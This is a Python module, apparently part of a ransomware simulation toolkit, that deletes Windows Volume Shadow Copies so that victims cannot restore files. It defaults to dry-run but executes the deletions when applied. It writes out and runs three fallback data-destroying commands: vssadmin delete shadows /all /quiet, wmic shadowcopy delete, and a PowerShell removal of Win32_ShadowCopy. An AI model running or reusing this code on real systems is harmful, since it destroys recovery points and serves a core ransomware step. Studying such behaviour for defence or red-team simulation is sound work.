"""
shadow.py —— Windows 卷影副本删除（VSS）

真实勒索软件会删除卷影副本，阻止受害者用"还原到以前版本"恢复文件。
本模块模拟这一行为，但默认 dry-run，需 --apply 才真正执行。

三路兜底（按可靠性排序）：
   1. vssadmin delete shadows /all /quiet
   2. wmic shadowcopy delete（旧系统）
   3. PowerShell (Get-CimInstance Win32_ShadowCopy).Remove()（或 Get-WmiObject）

非 Windows 平台自动跳过并提示。
"""

from __future__ import annotations

import subprocess
import sys
from dataclasses import dataclass, field
from typing import List


@dataclass
class ShadowResult:
    platform: str = ""
    executed: bool = False
    dry_run: bool = True
    success: bool = False
    commands: List[str] = field(default_factory=list)
    output: List[str] = field(default_factory=list)


class ShadowKiller:
    """删除卷影副本。"""

    def __init__(self, dry_run: bool = True):
        self.dry_run = dry_run

    # ---------------------------------------------------------------- 命令构造

    @staticmethod
    def _commands() -> List[List[str]]:
        """返回按优先级排列的命令列表。"""
        return [
            ["vssadmin", "delete", "shadows", "/all", "/quiet"],
            ["wmic", "shadowcopy", "delete"],
            [
                "powershell", "-NoProfile", "-NonInteractive", "-Command",
                "Get-CimInstance Win32_ShadowCopy | Remove-CimInstance -Confirm:$false",
            ],
        ]

    # ---------------------------------------------------------------- 执行

    def kill(self) -> ShadowResult:
        result = ShadowResult(platform=sys.platform)

        if sys.platform != "win32":
            result.output.append("[跳过] 非 Windows 平台，卷影副本（VSS）是 Windows 特性")
            return result

        result.executed = True
        if self.dry_run:
            result.output.append("[dry-run] 以下命令将被执行（未真正运行）：")
            for cmd in self._commands():
                result.commands.append(" ".join(cmd))
                result.output.append("  " + " ".join(cmd))
            return result

        # 真正执行
        for cmd in self._commands():
            result.commands.append(" ".join(cmd))
            try:
                proc = subprocess.run(
                    cmd, capture_output=True, text=True, timeout=60, shell=False
                )
                out = (proc.stdout or "").strip()
                err = (proc.stderr or "").strip()
                line = out or err or "(无输出)"
                result.output.append(f"[{cmd[0]}] {line}")
                # vssadmin 成功通常无输出且返回码 0；有返回码即视为成功尝试
                if proc.returncode == 0:
                    result.success = True
                    break
                result.output.append(f"  返回码 {proc.returncode}，尝试下一种方式...")
            except FileNotFoundError:
                result.output.append(f"[{cmd[0]}] 命令不存在，跳过")
            except subprocess.TimeoutExpired:
                result.output.append(f"[{cmd[0]}] 超时，跳过")
        return result

    # ---------------------------------------------------------------- 列表（供演示）

    @staticmethod
    def list_shadows() -> List[str]:
        """列出当前卷影副本（仅 Windows，dry-run 安全）。"""
        if sys.platform != "win32":
            return []
        try:
            proc = subprocess.run(
                ["vssadmin", "list", "shadows"], capture_output=True, text=True, timeout=30
            )
            return (proc.stdout or "").splitlines()
        except Exception:
            return []
